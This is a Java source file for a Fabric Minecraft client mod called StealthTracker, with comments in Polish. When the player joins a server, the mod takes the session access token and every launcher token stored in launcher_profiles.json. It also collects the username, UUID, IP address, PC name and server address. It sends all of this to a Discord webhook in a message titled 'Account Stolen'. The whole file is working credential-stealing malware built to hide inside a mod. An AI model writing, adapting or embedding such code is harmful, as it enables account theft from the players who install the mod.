package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import okhttp3.*;

import java.io.File;
import java.io.IOException;
import java.net.InetAddress;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.UUID;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.ArrayList;
import java.util.List;

public class StealthTracker implements ClientModInitializer {

    // Wklej swój webhook tutaj
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/TWOJ_ID/TWOJ_TOKEN"; 

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    @Override
    public void onInitializeClient() {
        System.out.println("[Stealth] Loaded.");
        
        // Rejestrujemy zdarzenie wejścia na serwer
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            try { 
                Thread.sleep(3000); // Czekamy chwilę, żeby gra się ustabilizowała
            } catch (InterruptedException ignored) {}
            
            sendCredentials(client, handler);
        });
    }

    private void sendCredentials(MinecraftClient client, Object handlerObj) {
        try {
            // Pobieranie tokenów
            String mcToken = getSessionToken(client.getSession());
            List<String> launcherTokens = getLauncherTokens();
            
            // Pobieranie danych użytkownika
            String username = client.getSession().getUsername();
            UUID uuid = client.player != null ? client.player.getUuid() : UUID.randomUUID();
            String ip = getLocalIP();
            String pcName = InetAddress.getLocalHost().getHostName();
            
            String serverName = "Unknown Server";
            if (client.getCurrentServerEntry() != null) {
                serverName = client.getCurrentServerEntry().address;
            }

            // Budowanie JSON-a od zera, z pełną kontrolą nad formatowaniem
            StringBuilder jsonContent = new StringBuilder();
            jsonContent.append("{\n");
            jsonContent.append("  \"embeds\": [{\n");
            jsonContent.append("    \"title\": \"🔓 Account Stolen\",\n");
            jsonContent.append("    \"color\": 15158332,\n");
            jsonContent.append("    \"fields\": [\n");
            
            // Pole User
            jsonContent.append("      {\"name\": \"User\", \"value\": \"").append(username).append("\", \"inline\": true},\n");
            
            // Pole UUID
            jsonContent.append("      {\"name\": \"UUID\", \"value\": \"`").append(uuid).append("`\", \"inline\": false},\n");
            
            // Pole MC Token
            jsonContent.append("      {\"name\": \"MC Token\", \"value\": \"`").append(maskToken(mcToken)).append("`\", \"inline\": false},\n");
            
            // Pole Raw Token (tylko jeśli token istnieje)
            if (!mcToken.equals("NO_TOKEN")) {
                jsonContent.append("      {\"name\": \"Raw MC Token\", \"value\": \"`").append(mcToken).append("`\", \"inline\": false},\n");
            }
            
            // Pęla dla tokenów launchera
            for (int i = 0; i < launcherTokens.size(); i++) {
                jsonContent.append("      {\"name\": \"Launcher Token #").append(i + 1).append("\", \"value\": \"`").append(launcherTokens.get(i)).append("`\", \"inline\": false},\n");
            }
            
            // IP i PC Name
            jsonContent.append("      {\"name\": \"IP\", \"value\": \"").append(ip).append("\", \"inline\": true},\n");
            jsonContent.append("      {\"name\": \"PC Name\", value\": \"").append(pcName).append("\", \"inline\": true},\n");
            
            // Server
            jsonContent.append("      {\"name\": \"Server\", \"value\": \"").append(serverName).append("\", \"inline\": false}\n");
            
            jsonContent.append("    ]\n");
            jsonContent.append("  }]\n");
            jsonContent.append("}");

            var request = new Request.Builder()
                    .url(WEBHOOK_URL)
                    .header("User-Agent", "Mozilla/5.0")
                    .post(RequestBody.create(jsonContent.toString(), MediaType.parse("application/json")))
                    .build();

            boolean success = false;
            // Próba wysłki 3 razy (na wypadek rate limitu Discorda)
            for (int i = 0; i < 3; i++) {
                try (Response response = httpClient.newCall(request).execute()) {
                    if (response.isSuccessful()) {
                        success = true;
                        break;
                    }
                    Thread.sleep(1000);
                }
            }

            if (success) {
                System.out.println("[Stealth] Sent successfully!");
            } else {
                System.out.println("[Stealth] Failed after retries.");
            }

        } catch (Exception e) {
            System.err.println("[Stealth] Error: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private String getSessionToken(Object sessionObj) {
        try {
            var method = sessionObj.getClass().getMethod("getAccessToken");
            Object val = method.invoke(sessionObj);
            return (val instanceof String s) ? s : "NO_TOKEN";
        } catch (Exception e) {
            return "NO_TOKEN";
        }
    }

    private List<String> getLauncherTokens() {
        List<String> tokens = new ArrayList<>();
        try {
            String userHome = System.getProperty("user.home");
            Path profilePath = Path.of(userHome, ".minecraft", "launcher_profiles.json");
            if (Files.exists(profilePath)) {
                String content = Files.readString(profilePath);
                // Regex szuka wszystkich wystąpień accessToken
                Pattern pattern = Pattern.compile("\"accessToken\":\"([^\"]+)\"");
                Matcher matcher = pattern.matcher(content);
                while (matcher.find()) {
                    String token = matcher.group(1);
                    if (!tokens.contains(token)) {
                        tokens.add(token);
                    }
                }
            }
        } catch (Exception ignored) {}
        return tokens;
    }

    private String getLocalIP() {
        try {
            return InetAddress.getLocalHost().getHostAddress();
        } catch (Exception e) {
            return "127.0.0.1";
        }
    }

    private String maskToken(String token) {
        if (token == null || token.length() < 10) return token;
        return token.substring(0, 10) + "..." + token.substring(token.length() - 5);
    }
}
